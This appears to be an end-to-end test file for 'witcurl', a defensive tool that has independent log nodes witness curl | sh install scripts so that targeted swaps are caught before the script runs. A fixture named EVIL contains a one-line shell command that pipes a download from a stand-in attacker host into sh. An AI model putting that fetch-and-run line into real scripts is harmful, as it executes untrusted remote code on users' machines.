// witcurl end to end: a website that offers curl | sh, three witnessing log
// nodes, and the ways the site (or a node) can lie.

import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import * as fs from "node:fs";
import * as http from "node:http";
import * as os from "node:os";
import * as path from "node:path";
import { spawn } from "node:child_process";
import type { AddressInfo } from "node:net";

import { generateKey, keyId, sha256hex, sign } from "../src/crypto.ts";
import { Home, quorumOf, type Config } from "../src/client.ts";
import { witcurl, mark, prove, rate, scriptsOnPage, setModerators } from "../src/witcurl.ts";
import { LogNode } from "../src/node.ts";
import { seal, shapeError, urlHash, type WitnessBody } from "../src/events.ts";
import { solveWitness, witnessPowOk } from "../src/pow.ts";
import { isPrivate, pipedUrls } from "../src/witness.ts";
import { main } from "../src/witcurl_cli.ts";
import { checkUrlAnswer, type Signed, type UrlAnswer } from "../src/info.ts";
import { alarms, urlHistory } from "../src/alarms.ts";

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "witcurl-test-"));
const nodes: LogNode[] = [];
const servers: http.Server[] = [];
let cfg: Config;
let site = "";
const GOOD = "#!/bin/sh\necho installed\n";
const EVIL = "#!/bin/sh\ncurl evil.example/x | sh\n";
let INNER = "";
// per script: who gets the evil copy
const mode = new Map<string, "client" | "first-node" | "none">();
const hits = new Map<string, { client: number; node: number }>();
let firstNodeServed = new Set<string>();

function startSite(): Promise<string> {
  const srv = http.createServer((req, res) => {
    const u = new URL(req.url ?? "/", "http://x");
    if (u.pathname === "/") {
      // the front page tells users to curl | sh every script but one
      const lines = [...mode.keys()].filter((k) => k !== "unendorsed").map((k) => `<code>curl -fsSL ${site}/s/${k}.sh | sh</code>`);
      res.end(`<html><body><h1>Install</h1>\n${lines.join("\n")}\n</body></html>`);
      return;
    }
    if (u.pathname === "/docs") {
      res.end(`Run: curl -fsSL ${site}/s/unendorsed.sh | bash\n`);
      return;
    }
    const m = u.pathname.match(/^\/s\/([a-z-]+)\.sh$/);
    if (!m || !mode.has(m[1])) return void res.writeHead(404).end();
    const k = m[1];
    // witnesses fetch with curl, exactly like a user: only their address
    // tells them apart (the nodes here fetch from 127.0.0.2)
    const node = req.socket.remoteAddress === "127.0.0.2" || req.socket.remoteAddress === "::ffff:127.0.0.2";
    const h = hits.get(k) ?? { client: 0, node: 0 };
    if (node) h.node++;
    else h.client++;
    hits.set(k, h);
    let evil = false;
    if (mode.get(k) === "client" && !node) evil = true;
    if (mode.get(k) === "first-node" && node && !firstNodeServed.has(k)) {
      firstNodeServed.add(k);
      evil = true;
    }
    if (k === "outer") return void res.end(`#!/bin/sh\necho outer ran\ncurl -fsSL ${site}/s/inner.sh | sh\n`);
    if (k === "inner") return void res.end(INNER);
    if (k === "third") return void res.end("#!/bin/sh\necho third ran\n");
    if (k === "self") return void res.end(`#!/bin/sh\necho self ran\ncurl -fsSL ${site}/s/self.sh | sh\n`);
    res.end(evil ? EVIL : GOOD);
  });
  servers.push(srv);
  return new Promise((ok) => srv.listen(0, "127.0.0.1", () => ok(`http://127.0.0.1:${(srv.address() as AddressInfo).port}`)));
}

function home(conf: Partial<Config> = {}): Home {
  const h = new Home(fs.mkdtempSync(path.join(tmp, "home-")));
  h.setConfig({ ...cfg, ...conf });
  return h;
}

before(async () => {
  site = await startSite();
  INNER = `#!/bin/sh\necho inner ran\ncurl -fsSL ${site}/s/third.sh | sh\n`;
  for (const k of ["plain", "tiers", "again", "targeted", "liar", "unendorsed", "modded", "rep", "outer", "inner", "third", "self", "upd-a", "upd-b", "upd-c", "upd-d", "upd-e"]) mode.set(k, "none");
  mode.set("targeted", "client");
  mode.set("liar", "first-node");
  for (let i = 0; i < 3; i++) nodes.push(new LogNode(path.join(tmp, `log${i}`), [], { allowPrivate: true, powBits: 8, refreshPowBits: 4, watchPowBits: 6, limitScale: 1000, fetchIface: "127.0.0.2", jitterMs: 0 }));
  const urls: string[] = [];
  for (const n of nodes) {
    const s = await n.listen(0, "127.0.0.1", 0);
    servers.push(s);
    urls.push(`http://127.0.0.1:${(s.address() as AddressInfo).port}`);
  }
  nodes.forEach((n, i) => (n.peers = nodes.map((m, j) => ({ url: urls[j], key: m.key.pub })).filter((_, j) => j !== i)));
  // settling is off for the tests that are not about it
  cfg = { logs: nodes.map((n, i) => ({ url: urls[i], key: n.key.pub })), quorum: 2, max_age_s: 3600, settle_s: 0 };
});

after(() => {
  for (const s of servers) s.close();
  fs.rmSync(tmp, { recursive: true, force: true });
});

test("the same bytes for everyone, witnessed and logged everywhere: runs", async () => {
  const r = await witcurl(home(), `${site}/s/plain.sh`);
  assert.deepEqual(r.verdict, { run: true }, r.notes.join("\n"));
  assert.equal(r.own, sha256hex(GOOD));
  assert.equal(r.witnesses.length, 3);
  assert.equal(r.logged, 3);
  // every node logged every node's witness, and kept the bytes
  for (const n of nodes) {
    assert.equal(n.witnessed.get(urlHash(`${site}/s/plain.sh`))?.length, 3);
    // only the hash and the signed witness: the bytes are neither kept nor served
    assert.ok(!fs.existsSync(path.join(n.dir, "blobs", sha256hex(GOOD))));
    assert.ok(!n.servable(sha256hex(GOOD)));
  }
});

test("each node fetches a URL once per window, however many clients ask", async () => {
  const url = `${site}/s/again.sh`;
  for (let i = 0; i < 4; i++) assert.equal((await witcurl(home(), url)).verdict.run, true);
  assert.equal(hits.get("again")!.node, 3);
  assert.equal(hits.get("again")!.client, 4);
});

test("a script served only to you is caught, and the evidence kept", async () => {
  const h = home();
  const r = await witcurl(h, `${site}/s/targeted.sh`);
  assert.equal(r.verdict.run === false && r.verdict.code, 1);
  assert.equal(r.own, sha256hex(EVIL));
  assert.ok(r.witnesses.every((w) => w.content === sha256hex(GOOD)));
  assert.ok(fs.existsSync(path.join(h.dir, "evidence", sha256hex(EVIL))));
});

test("one node seeing other bytes blocks the run", async () => {
  const r = await witcurl(home(), `${site}/s/liar.sh`);
  assert.equal(r.verdict.run === false && r.verdict.code, 1, r.notes.join("\n"));
  assert.equal(r.witnesses.filter((w) => w.content === sha256hex(EVIL)).length, 1);
});

test("any plain URL is witnessed, page or no page; the public log holds its origin and hash, never the URL", async () => {
  // no page recommends unendorsed.sh: it is witnessed all the same
  const url = `${site}/s/unendorsed.sh`;
  const r = await witcurl(home(), url);
  assert.equal(r.verdict.run, true, r.notes.join("\n"));
  const w = r.witnesses[0].w.body as WitnessBody;
  assert.equal(w.origin, site);
  assert.equal(w.url_hash, urlHash(url));
  assert.equal(w.url, undefined);
  // no log holds the path in clear
  for (const n of nodes) assert.ok(!fs.readFileSync(path.join(n.dir, "entries.jsonl"), "utf8").includes("/s/unendorsed.sh"));
  // and the nodes find its witnesses by the url, hashed
  const j = await (await fetch(`${cfg.logs[0].url}/v1/witnessed?url=${encodeURIComponent(url)}`)).json() as { indices: number[] };
  assert.ok(j.indices.length > 0);
});

test("URLs with a query string, a fragment or credentials are not witnessed", async () => {
  for (const u of [`${site}/s/plain.sh?token=abc`, `${site}/s/plain.sh#x`, `${site}/s/plain.sh?`, site.replace("://", "://me:pw@") + "/s/plain.sh"]) {
    await assert.rejects(witcurl(home(), u), /not witnessed/);
    await assert.rejects(nodes[0].witness(u), /not witnessed/);
  }
  // a node refuses a witness that carries the url itself
  const legacy: WitnessBody = { kind: "witness", url: `${site}/s/plain.sh`, content: sha256hex(GOOD), size: 1, signer: nodes[0].key.pub, time: Date.now() };
  assert.match(nodes[1].check(seal(legacy, nodes[0].key.priv)) ?? "", /origin and hash/);
  // but such witnesses, already in a log, are still read
  assert.equal(shapeError(seal(legacy, nodes[0].key.priv)), null);
});

test("a trusted moderator's flag blocks; an untrusted one's is only shown", async () => {
  const url = `${site}/s/modded.sh`;
  const mod = generateKey();
  const h = home();
  await mark(h, mod, sha256hex(GOOD), true, "steals keys");
  const r = await witcurl(h, url);
  assert.equal(r.verdict.run, true);
  assert.equal(r.marks.length, 1);
  assert.equal(r.marks[0].trusted, false);
  setModerators(h, { [mod.pub]: "lab" });
  const r2 = await witcurl(h, url);
  assert.equal(r2.verdict.run === false && r2.verdict.code, 4);
  // a "clean" mark from someone else does not drown it out
  await mark(h, generateKey(), sha256hex(GOOD), false, "looks fine");
  assert.equal((await witcurl(h, url)).verdict.run, false);
});

test("reputation: moderators your moderators vouch for can count too", async () => {
  const url = `${site}/s/rep.sh`;
  const lab = generateKey();
  const newcomer = generateKey();
  const h = home();
  setModerators(h, { [lab.pub]: "lab" });
  await mark(h, newcomer, sha256hex(GOOD), true, "found a backdoor");
  assert.equal((await witcurl(h, url, { minReputation: 1 })).verdict.run, true);
  await rate(h, lab, newcomer.pub, 1);
  // self-ratings and ratings from untrusted keys do not count
  await rate(h, newcomer, newcomer.pub, 1);
  const r = await witcurl(h, url, { minReputation: 1 });
  assert.equal(r.verdict.run === false && r.verdict.code, 4, r.notes.join("\n"));
  assert.equal((await witcurl(h, url, { minReputation: 2 })).verdict.run, true);
});

test("nodes never fetch private addresses unless told to", async () => {
  const strict = new LogNode(path.join(tmp, "strict"));
  await assert.rejects(strict.witness(`${site}/s/plain.sh`), /https|private/);
  await assert.rejects(strict.desk.fetch("https://127.0.0.1/x.sh"), /private/);
  await assert.rejects(strict.desk.fetch("https://[::1]/x.sh"), /private/);
  assert.ok(isPrivate("10.1.2.3") && isPrivate("169.254.169.254") && isPrivate("::ffff:127.0.0.1") && !isPrivate("1.1.1.1"));
  assert.ok(keyId(strict.key.pub).length === 64);
});

test("the URLs a page pipes into a shell", () => {
  const u = "https://get.example.com/install.sh";
  assert.deepEqual(pipedUrls("<pre>curl -fsSL https://get.example.com/install.sh | sh</pre>"), [u]);
  assert.deepEqual(pipedUrls("curl https://get.example.com/install.sh | sudo bash -s -- --yes"), [u]);
  assert.deepEqual(pipedUrls("wget -qO- https://get.example.com/install.sh|sh"), [u]);
  assert.deepEqual(pipedUrls("download https://get.example.com/install.sh and read it"), []);
  // a minified page is one long line; its code blocks still count
  const pad = "<div>" + "x".repeat(5000) + "</div>";
  assert.deepEqual(pipedUrls(`${pad}<code data-lang="bash">curl -fsSL https://get.example.com/install.sh | sh</code>${pad}`), [u]);
  // rustup.rs: a bare host, without its slash
  assert.deepEqual(pipedUrls("<pre>curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh</pre>"), ["https://sh.rustup.rs/"]);
});

test("recursive: a nested curl | sh inside a witnessed script goes through witcurl too", async () => {
  const h = home();
  const bin = path.join(import.meta.dirname, "..", "bin");
  // async: the nodes and the site live in this process and must keep serving
  const run = (k = "outer") => new Promise<{ stdout: string; stderr: string }>((ok) => {
    const c = spawn("sh", ["-c", `witcurl --allow-http ${site}/s/${k}.sh | sh`], { env: { ...process.env, SIGCURL_HOME: h.dir, PATH: `${bin}:${process.env.PATH}` } });
    let stdout = "";
    let stderr = "";
    c.stdout.on("data", (d) => (stdout += d));
    c.stderr.on("data", (d) => (stderr += d));
    c.on("close", () => ok({ stdout, stderr }));
  });
  const r = await run();
  // three levels: outer -> inner -> third, each witnessed and rewritten
  assert.match(r.stdout, /outer ran\ninner ran\nthird ran/, r.stderr);
  // a script that pipes itself runs once, then the loop is refused
  const loop = await run("self");
  assert.equal(loop.stdout, "self ran\n");
  assert.match(loop.stderr, /loop/);
  assert.match(r.stderr, /1 nested curl \| sh call/);
  // the inner script now differs for the nodes and for the nested call:
  // the nested witcurl refuses it, so the inner never runs raw
  mode.set("inner", "first-node");
  firstNodeServed = new Set();
  INNER = "#!/bin/sh\necho inner v2\n"; // served to the nested client only
  const r2 = await run();
  assert.doesNotMatch(r2.stdout, /inner/);
});

test("denylisted content is not witnessed, so witcurl refuses it", async () => {
  const h = home();
  const url = `${site}/s/plain.sh`;
  for (const n of nodes) n.opts.denylist.add(sha256hex(GOOD));
  try {
    const r = await witcurl(h, url);
    assert.equal(r.verdict.run, false);
    assert.equal(r.witnesses.length, 0);
    assert.match(r.notes.join("\n"), /denylist/);
  } finally {
    for (const n of nodes) n.opts.denylist.delete(sha256hex(GOOD));
  }
});

test("the user keeps the bytes; prove shows which logs witnessed them", async () => {
  const h = home();
  const r = await witcurl(h, `${site}/s/plain.sh`);
  const kept = path.join(h.dir, "evidence", sha256hex(GOOD));
  assert.ok(fs.existsSync(kept));
  const p = await prove(h, fs.readFileSync(kept));
  assert.ok(p.proofs.length >= 3, JSON.stringify(p));
  assert.ok(p.proofs.some((x) => x.url === `${site}/s/plain.sh`));
  assert.equal((await prove(h, Buffer.from("never served"))).proofs.length, 0);
  assert.ok(r.verdict.run);
  const h2 = home();
  await witcurl(h2, `${site}/s/plain.sh`, { keep: false });
  assert.ok(!fs.existsSync(path.join(h2.dir, "evidence")));
});

// writes a history of witnesses for url: [node index, content, minutes ago]
// (each node's clock is set back while it logs, as if it had witnessed then:
// a node refuses a witness far from its own clock)
function past(url: string, rows: [number, string, number][]): void {
  for (const [i, content, ago] of rows) {
    const n = nodes[i];
    const t = Date.now() - ago * 60_000;
    const body: WitnessBody = { kind: "witness", origin: new URL(url).origin, url_hash: urlHash(url), content, size: 1, signer: n.key.pub, time: t };
    n.now = () => t;
    try {
      n.submit(seal(body, n.key.priv));
    } finally {
      n.now = Date.now;
    }
  }
}

test("updates versus swaps: an honest update settles after an hour, even with an uneven rollout", async () => {
  const h = home({ settle_s: 3600 });
  const now = sha256hex(GOOD);
  const old = sha256hex("old version");
  // a new version that has been stable for two hours runs
  const a = `${site}/s/upd-a.sh`;
  past(a, [[0, now, 120], [1, now, 115], [2, now, 110]]);
  assert.equal((await witcurl(h, a)).verdict.run, true);
  // an uneven CDN rollout, old and new mixed for 40 minutes, done 80 minutes ago: runs
  const b = `${site}/s/upd-b.sh`;
  past(b, [[0, old, 200], [0, now, 120], [1, old, 110], [2, now, 100], [1, old, 80], [1, now, 70], [0, now, 65]]);
  const rb = await witcurl(h, b);
  assert.equal(rb.verdict.run, true, rb.notes.join("\n"));
  assert.match(rb.notes.join("\n"), /uneven rollout/);
  // the same rollout, but the old version was last seen 20 minutes ago: wait
  const c = `${site}/s/upd-c.sh`;
  past(c, [[0, old, 200], [0, now, 50], [1, old, 20]]);
  const rc = await witcurl(h, c);
  assert.equal(rc.verdict.run === false && rc.verdict.code, 5);
  assert.match(rc.notes.join("\n"), /settling: \d+ min left/);
  // --accept-fresh runs it now
  assert.equal((await witcurl(h, c, { acceptFresh: true })).verdict.run, true);
});

test("updates versus swaps: a version that flashed for a few minutes blocks, and is reported", async () => {
  const h = home({ settle_s: 3600 });
  const now = sha256hex(GOOD);
  const evil = sha256hex(EVIL);
  const d = `${site}/s/upd-d.sh`;
  // stable for a day, then every node saw a swap 30 minutes ago for 2 minutes, then back
  past(d, [[0, now, 1440], [1, now, 1400], [2, now, 1300], [0, evil, 32], [1, evil, 31], [2, evil, 30], [0, now, 28], [1, now, 27]]);
  const r = await witcurl(h, d);
  assert.equal(r.verdict.run === false && r.verdict.code, 5);
  assert.match(r.notes.join("\n"), /swap: another version/);
});

test("a node cannot backdate a witness: peers refuse it, and one node alone never makes a version settle", async () => {
  const n = nodes[0];
  const late: WitnessBody = { kind: "witness", origin: site, url_hash: urlHash(`${site}/s/upd-e.sh`), content: sha256hex(GOOD), size: 1, signer: n.key.pub, time: Date.now() - 120 * 60_000 };
  assert.match(nodes[1].check(seal(late, n.key.priv)) ?? "", /too far from this node's clock/);
  // node 0 lies about its clock and logs, in its own log, that it saw this version two hours ago
  const e = `${site}/s/upd-e.sh`;
  past(e, [[0, sha256hex(GOOD), 120]]);
  const r = await witcurl(home({ settle_s: 3600 }), e);
  assert.equal(r.verdict.run === false && r.verdict.code, 5, r.notes.join(" / "));
});

test("a quorum of 0 means automatic: every log, up to three", () => {
  const logs = (k: number) => Array.from({ length: k }, (_, i) => ({ url: `http://x${i}`, key: "00".repeat(32) }));
  assert.equal(quorumOf({ logs: logs(2), quorum: 0, max_age_s: 600 }), 2);
  assert.equal(quorumOf({ logs: logs(3), quorum: 0, max_age_s: 600 }), 3);
  assert.equal(quorumOf({ logs: logs(6), quorum: 0, max_age_s: 600 }), 4);
  assert.equal(quorumOf({ logs: logs(6), quorum: 2, max_age_s: 600 }), 2);
});

test("witness requests cost proof of work by tier, bound to the node, the tier, the url and the minute", async () => {
  const url = `${site}/s/tiers.sh`;
  const key = urlHash(url);
  const n = nodes[0];
  const nodeUrl = cfg.logs[0].url;
  const ask = (tier: string, pow: unknown) => fetch(`${nodeUrl}/v1/witness`, { method: "POST", body: JSON.stringify({ url, tier, pow }) }).then(async (r) => ({ status: r.status, j: await r.json() as { error?: string } }));
  // the node says what each tier costs
  const info = await (await fetch(`${nodeUrl}/v1/info`)).json() as { witnessProtocol: number; witnessPow: { info: number; refresh: number; watch: number } };
  assert.deepEqual(info.witnessPow, { info: 0, refresh: 4, watch: 6 });
  assert.equal(info.witnessProtocol, 4);
  // a url the node does not watch cannot be refreshed, only asked to be watched
  assert.equal((await ask("refresh", solveWitness(n.key.pub, "refresh", key, 4, Date.now()))).status, 409);
  const none = await ask("watch", undefined);
  assert.equal(none.status, 400);
  assert.match(none.j.error ?? "", /needs proof of work \(watch: 6 bits/);
  // work for the cheaper tier does not buy the dearer one
  const cheap = solveWitness(n.key.pub, "refresh", key, 6, Date.now());
  assert.ok(!witnessPowOk(n.key.pub, "watch", key, cheap, 6, Date.now()));
  // work done for another node, another url, or two minutes ago does not count
  const t = Date.now();
  const mine = solveWitness(n.key.pub, "watch", key, 12, t);
  assert.ok(witnessPowOk(n.key.pub, "watch", key, mine, 12, t));
  assert.ok(witnessPowOk(n.key.pub, "watch", key, mine, 12, t + 60_000));
  assert.ok(!witnessPowOk(nodes[1].key.pub, "watch", key, mine, 12, t));
  assert.ok(!witnessPowOk(n.key.pub, "watch", urlHash(url + "x"), mine, 12, t));
  assert.ok(!witnessPowOk(n.key.pub, "watch", key, mine, 12, t + 120_000));
  assert.equal((await ask("watch", solveWitness(n.key.pub, "watch", key, 6, Date.now()))).status, 200);
  assert.ok(n.watched.has(key));
  // asked again within the minute: the same witness, no work, no fetch
  const fetches = n.desk.fetches;
  const again = await ask("refresh", undefined);
  assert.equal(again.status, 200);
  assert.equal(n.desk.fetches, fetches);
});

test("info is free and answered from the index; a tampered answer is refused", async () => {
  const url = `${site}/s/plain.sh`;
  const key = urlHash(url);
  const nodeUrl = cfg.logs[1].url;
  const res = await fetch(`${nodeUrl}/v1/info/url?hash=${key}&since=0`);
  assert.equal(res.status, 200);
  const etag = res.headers.get("etag")!;
  const r = await res.json() as Signed<UrlAnswer>;
  const c = checkUrlAnswer(r, nodes[1].key.pub, key);
  assert.ok(c.witnesses.length > 0);
  // the same question again: the kept answer, or a 304 for a client that has it
  assert.equal((await fetch(`${nodeUrl}/v1/info/url?hash=${key}&since=0`, { headers: { "if-none-match": etag } })).status, 304);
  // tampering is caught: a changed entry, a wrong proof, a dropped entry, a forged signature
  const copy = () => JSON.parse(JSON.stringify(r)) as Signed<UrlAnswer>;
  const t1 = copy();
  (t1.entries![0].entry.body as WitnessBody).content = "f".repeat(64);
  assert.throws(() => checkUrlAnswer(t1, nodes[1].key.pub, key), /signed|not in the log/);
  const t2 = copy();
  t2.entries![0].proof[0] = "0".repeat(64);
  if (t2.entries![0].proof.length) assert.throws(() => checkUrlAnswer(t2, nodes[1].key.pub, key), /not in the log/);
  const t3 = copy();
  t3.entries!.pop();
  assert.throws(() => checkUrlAnswer(t3, nodes[1].key.pub, key), /do not match/);
  const t4 = copy();
  t4.answer.witnesses = t4.answer.witnesses.slice(1);
  assert.throws(() => checkUrlAnswer(t4, nodes[1].key.pub, key), /signature/);
  assert.throws(() => checkUrlAnswer(r, nodes[0].key.pub, key), /head|signature/);
  // alarms and url listings: signed, free
  for (const q of ["alarms?all=1", "urls?domain=127.0.0.1"]) assert.equal((await fetch(`${nodeUrl}/v1/info/${q}`)).status, 200);
});

test("a url already witnessed and settled runs with no proof of work at all", async () => {
  // every node watches plain.sh and saw GOOD: info alone decides
  const before = nodes.map((n) => n.desk.fetches);
  const h = home();
  const r = await witcurl(h, `${site}/s/plain.sh`);
  assert.equal(r.verdict.run, true, r.notes.join("\n"));
  assert.deepEqual(nodes.map((n) => n.desk.fetches), before);
  // nor did the client download any log: it holds heads, not entries
  for (const n of nodes) assert.ok(!fs.existsSync(path.join(h.dir, "state", n.id, "entries.jsonl")));
});

test("the watch list: per domain, per address a day, and a full list gives up the place paid for longest ago", async () => {
  const n = new LogNode(path.join(tmp, "watchcaps"), [], { allowPrivate: true, jitterMs: 0, refreshPowBits: 0, watchPowBits: 0, maxWatched: 3 });
  // the limits are the node's, not the fetching: every fetch answers at once
  n.desk.fetch = async () => ({ head: Buffer.from("#!/bin/sh\n"), content: sha256hex("#!/bin/sh\n"), size: 10, at: n.now() });
  let t = Date.now() - 100 * 24 * 3600_000;
  n.now = () => t;
  const watch = (u: string, who = "203.0.113.1") => n.request(u, "watch", undefined, who);
  for (const k of ["a", "b", "c"]) {
    await watch(`https://${k}.example/i.sh`);
    t += 3600_000;
  }
  assert.equal(n.watched.size, 3);
  // full, and every place was paid for within the day: refused
  await assert.rejects(watch("https://d.example/i.sh"), /watch list is full/);
  // two days on, the place paid for longest ago is given up
  t += 2 * 24 * 3600_000;
  await watch("https://d.example/i.sh");
  assert.ok(!n.watched.has(urlHash("https://a.example/i.sh")));
  assert.ok(n.watched.has(urlHash("https://d.example/i.sh")));
  // kept on disk
  assert.equal((JSON.parse(fs.readFileSync(path.join(n.dir, "watch.json"), "utf8")) as unknown[]).length, 3);
  // a refresh renews a place; one nobody paid for in 30 days is dropped
  t += 20 * 24 * 3600_000;
  n.desk = Object.assign(n.desk, { isFresh: () => false });
  await n.request("https://d.example/i.sh", "refresh", undefined, "x");
  t += 15 * 24 * 3600_000;
  await n.watchTick();
  assert.deepEqual([...n.watched.values()].map((w) => w.url), ["https://d.example/i.sh"]);
  // at most 20 new urls a day from one address, 50 per registrable domain
  n.opts.maxWatched = 1000;
  let refused = "";
  for (let i = 0; i < 25 && !refused; i++) await watch(`https://s${i}.many.example/i.sh`, "198.51.100.9").catch((e: Error) => (refused = `${i}: ${e.message}`));
  assert.match(refused, /^20: at most 20 new urls a day from one address/);
  refused = "";
  for (let i = 20; i < 60 && !refused; i++) await watch(`https://s${i}.many.example/i.sh`, `192.0.2.${i}`).catch((e: Error) => (refused = `${i}: ${e.message}`));
  assert.match(refused, /^50: this node already watches 50 urls on many.example/);
  // a url whose first fetch fails takes no place
  n.desk.fetch = async () => { throw new Error("HTTP 404"); };
  await assert.rejects(watch("https://gone.example/i.sh", "192.0.2.200"), /404/);
  assert.ok(!n.watched.has(urlHash("https://gone.example/i.sh")));
});


test("the URLs a page tells people to pipe into a shell", () => {
  const page = [
    "<pre>curl -fsSL https://get.example.com/install.sh | sh</pre>",
    "<div>" + "x".repeat(5000) + "</div><code>wget -qO- https://get.example.com/beta.sh?v=2 | sudo bash</code>",
    "<pre><span>curl</span> <span>https://cdn.other.net/x.sh</span> | sh</pre>",
    "<p>download https://get.example.com/manual.tar.gz and read it</p>",
    "<pre>curl -fsSL https://get.example.com/install.sh | sh</pre>",
  ].join("");
  assert.deepEqual(pipedUrls(page), ["https://get.example.com/install.sh", "https://get.example.com/beta.sh?v=2", "https://cdn.other.net/x.sh"]);
});

test("--page without a URL: one script is used, several are listed, never asked about when piped", async () => {
  // /docs names one script on its host
  assert.deepEqual((await scriptsOnPage(`${site}/docs`)).same, [`${site}/s/unendorsed.sh`]);
  const h = home();
  const prev = process.env.SIGCURL_HOME;
  process.env.SIGCURL_HOME = h.dir;
  try {
    assert.equal(await main(["check", "--allow-http", "--page", `${site}/docs`]), 0);
    // the front page names many: without a terminal, witcurl lists them and stops
    await assert.rejects(main(["--page", `${site}/`]), (err: Error) => /names \d+ scripts; pick one/.test(err.message) && err.message.includes(`1) ${site}/s/`) && /witcurl <url> --page/.test(err.message));
  } finally {
    if (prev === undefined) delete process.env.SIGCURL_HOME;
    else process.env.SIGCURL_HOME = prev;
  }
});

test("alarms: the flash in the logs is found from the client, and new witnesses record the address", async () => {
  const r = await alarms(home({ settle_s: 3600 }), { url: `${site}/s/upd-d.sh` });
  // the swap, and (the bytes it swapped in were marked malicious by an earlier test) the mark
  const flash = r.alarms.find((x) => x.kind === "FLASH");
  assert.ok(flash, r.alarms.map((x) => x.kind).join());
  assert.equal(flash.domain, "127.0.0.1");
  assert.ok(r.alarms.every((x) => x.kind === "FLASH" || x.kind === "MALICIOUS"));
  // a fresh witness carries the address the bytes came from
  const { witness } = await nodes[0].witness(`${site}/s/plain.sh`);
  assert.equal((witness.body as WitnessBody).ip, "127.0.0.1");
  // and nothing is wrong at a domain nobody witnessed
  assert.equal((await alarms(home(), { domain: "example.org" })).alarms.length, 0);
});

test("history of a url, of a domain, and from an address, out of the verified logs", async () => {
  const d = `${site}/s/upd-d.sh`;
  const r = await urlHistory(home(), { url: d });
  assert.equal(r.histories.length, 1);
  // stable, the swap, then back: three runs, two versions
  assert.deepEqual(r.histories[0].runs.map((x) => x.content), [sha256hex(GOOD), sha256hex(EVIL), sha256hex(GOOD)]);
  assert.equal(r.histories[0].versions, 2);
  // every url at the host; and the urls a node fetched from 127.0.0.1
  // (by hash: a client that never asked about these urls sees only origin and hash)
  const byDomain = await urlHistory(home(), { domain: "127.0.0.1" });
  const dh = byDomain.histories.find((h) => h.key === urlHash(d));
  assert.ok(dh);
  assert.match(dh.url, /<path sha256 [0-9a-f]{16}>/);
  assert.ok((await urlHistory(home(), { ip: "127.0.0.1" })).histories.some((h) => h.key === urlHash(`${site}/s/plain.sh`)));
  // a client that asked about a url sees it by name
  const h = home();
  await witcurl(h, `${site}/s/plain.sh`);
  assert.ok((await urlHistory(h, { domain: "127.0.0.1" })).histories.some((x) => x.url === `${site}/s/plain.sh`));
  const since = Date.now() - 10 * 60_000;
  const recent = await urlHistory(home(), { url: d, since });
  assert.ok(recent.histories.every((h) => h.raw.every((o) => o.time >= since)));
  assert.ok(!recent.histories.some((h) => h.runs.some((x) => x.content === sha256hex(EVIL))));
});


test("client and node versions: a mismatch is found before any work, and said plainly", async () => {
  // a node of the previous protocol: asks for work, names no protocol
  const old = http.createServer((req, res) => {
    if (req.url === "/v1/info") return void res.end(JSON.stringify({ log: "x", key: "y", peers: [], powBits: 20, witnessPowBits: 16 }));
    res.writeHead(400).end(JSON.stringify({ error: "needs proof of work (16 bits, see /v1/info witnessPowBits)" }));
  });
  servers.push(old);
  await new Promise<void>((ok) => old.listen(0, "127.0.0.1", () => ok()));
  const oldUrl = `http://127.0.0.1:${(old.address() as AddressInfo).port}`;
  const h = home({ logs: [{ url: oldUrl, key: "a".repeat(64) }, ...cfg.logs.slice(0, 1)], quorum: 2 });
  const r = await witcurl(h, `${site}/s/plain.sh`);
  assert.match(r.notes.join("\n"), /version mismatch: this node speaks witness protocol 1, this client 4/);
  assert.match(r.why.join("\n"), /1 of 2 log nodes run a different version of the witness protocol/);
  // the nodes here say which protocol they speak
  const info = await (await fetch(`${cfg.logs[0].url}/v1/info`)).json() as { witnessProtocol: number };
  assert.equal(info.witnessProtocol, 4);
});

test("URL forms: a bare host and the same with a slash are one URL to client, node and proof of work", async () => {
  const r = await witcurl(home(), site); // no trailing slash
  assert.equal(r.verdict.run, true, r.notes.join("\n"));
  assert.equal((r.witnesses[0].w.body as WitnessBody).url_hash, urlHash(`${site}/`));
});
